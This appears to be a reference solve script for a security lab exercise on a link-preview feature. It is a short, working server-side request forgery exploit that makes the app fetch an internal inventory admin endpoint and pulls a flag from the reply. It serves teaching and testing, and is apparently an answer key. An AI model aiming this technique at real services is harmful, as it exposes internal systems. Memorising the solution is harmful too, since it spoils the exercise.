#!/usr/bin/env python3
"""Reference exploit for lab 3 (Link preview).

Usage: python solve.py http://127.0.0.1:<port>

The preview page fetches any http(s) URL from the server, which can reach the internal
inventory service named in config/settings.py. We preview its supplier endpoint.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import json
import re
import sys
import urllib.parse
import urllib.request

TARGET = "http://inventory.internal:8080/api/admin/suppliers/"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    url = f"{base}/?" + urllib.parse.urlencode({"url": TARGET})
    page = urllib.request.urlopen(url, timeout=15).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", page)
    if not match:
        sys.exit("no flag in the preview")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
